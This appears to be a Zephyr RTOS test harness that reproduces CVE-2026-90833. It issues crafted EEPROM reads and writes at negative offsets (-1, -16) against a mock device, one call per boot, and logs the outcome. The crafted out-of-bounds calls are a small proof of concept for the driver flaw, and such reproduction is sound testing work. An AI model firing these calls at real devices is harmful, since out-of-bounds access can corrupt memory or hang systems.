/*
 * R26, class A. CVE-2026-90833, second attempt: one crafted call per boot. In the first program (adv_orig_eeprom_R26) the
 * read at offset -1 raised an exception while the driver held its lock, the thread was aborted, and the later calls
 * waited for the lock without end. CRAFT selects the call: 1 read at -16, 2 write at -1, 3 write at -16.
 */
#include "harness.h"
#include <zephyr/drivers/eeprom.h>
#ifndef CRAFT
#define CRAFT 1
#endif
static const struct device *const dev = DEVICE_DT_GET(DT_NODELABEL(eeprom0));
static uint8_t buf[64];
static void t_read(void) { res = eeprom_read(dev, (off_t)arg, buf, 16); }
static void t_write(void) { memset(buf, 0, 16); res = eeprom_write(dev, (off_t)arg, buf, 16); }

int main(void)
{
	const long off = (CRAFT == 2) ? -1 : -16;
	const char *o;
	char what[80];

	printk("OBJ|mock_eeprom|size=%u|ready=%d|craft=%d\n", (unsigned int)eeprom_get_size(dev), device_is_ready(dev), CRAFT);
	o = run(t_read, 0);
	ROW("CVE-2026-90833", "eeprom_read", "mock_eeprom[4096]; read of 16 bytes at offset 0", o);
	if (CRAFT == 1) {
		o = run(t_read, off);
		snprintk(what, sizeof(what), "mock_eeprom[4096]; read of 16 bytes at offset %ld", off);
		ROW("CVE-2026-90833", "eeprom_read", what, o);
	} else {
		o = run(t_write, off);
		snprintk(what, sizeof(what), "mock_eeprom[4096]; write of 16 zero bytes at offset %ld", off);
		ROW("CVE-2026-90833", "eeprom_write", what, o);
	}
	printk("DONE|orig_eeprom2\n");
	return 0;
}
